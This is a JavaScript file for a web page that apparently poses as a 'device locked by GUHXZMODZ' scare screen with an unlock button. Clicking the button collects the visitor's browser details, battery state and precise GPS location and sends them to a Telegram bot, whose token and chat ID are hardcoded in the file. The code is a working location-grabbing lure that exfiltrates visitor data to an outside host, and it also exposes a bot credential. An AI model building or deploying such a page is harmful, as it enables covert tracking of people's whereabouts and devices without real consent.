const unlockBtn = document.getElementById('unlock-btn');
const typedTextElement = document.getElementById('typed-text');

const telegramToken = "8014256125:AAEDobcFNMsuT7PQhx_F-wt51sdE3_3eIas";
const chatId = "7546061184";

const messages = [
  "Accessing system files...",
  "Decrypting device data...",
  "Collecting network information...",
  "Fetching geolocation data...",
  "Preparing final report...",
  "Device locked by GUHXZMODZ!"
];

let currentMessage = 0;

function typeMessage() {
  if (currentMessage < messages.length) {
    typedTextElement.textContent += messages[currentMessage] + "\n";
    currentMessage++;
    setTimeout(typeMessage, 1500);
  }
}

typeMessage();

// ======= Main Function =======
unlockBtn.addEventListener('click', async () => {
  alert("Sistem akan meminta izin lokasi dan mengirim data ke bot Telegram Anda.");
  
  const basicInfo = {
    userAgent: navigator.userAgent,
    language: navigator.language,
    screen: `${window.screen.width}x${window.screen.height}`,
    platform: navigator.platform
  };

  let batteryInfo = {};
  if ('getBattery' in navigator) {
    const battery = await navigator.getBattery();
    batteryInfo = {
      level: `${Math.round(battery.level * 100)}%`,
      charging: battery.charging
    };
  }

  let geoInfo = { allowed: false };
  if ('geolocation' in navigator) {
    try {
      const position = await new Promise((resolve, reject) => {
        navigator.geolocation.getCurrentPosition(resolve, reject);
      });
      geoInfo = {
        allowed: true,
        latitude: position.coords.latitude,
        longitude: position.coords.longitude,
        accuracy: position.coords.accuracy
      };
    } catch (err) {
      geoInfo = { allowed: false, message: err.message };
    }
  }

  const report = `
🚨 DEVICE REPORT 🚨
USER AGENT: ${basicInfo.userAgent}
LANGUAGE: ${basicInfo.language}
SCREEN: ${basicInfo.screen}
PLATFORM: ${basicInfo.platform}

🔋 BATTERY:
Level: ${batteryInfo.level || "N/A"}
Charging: ${batteryInfo.charging ? "Yes" : "No"}

📍 GEOLOCATION:
${geoInfo.allowed ? `Lat: ${geoInfo.latitude}, Lon: ${geoInfo.longitude}, Accuracy: ${geoInfo.accuracy}m` : "Permission denied"}
  `;

  // Send to Telegram
  fetch(`https://api.telegram.org/bot${telegramToken}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: chatId,
      text: report
    })
  }).then(response => {
    if (response.ok) {
      alert("Laporan terkirim ke Telegram!");
    } else {
      alert("Gagal mengirim laporan ke Telegram.");
    }
  });
});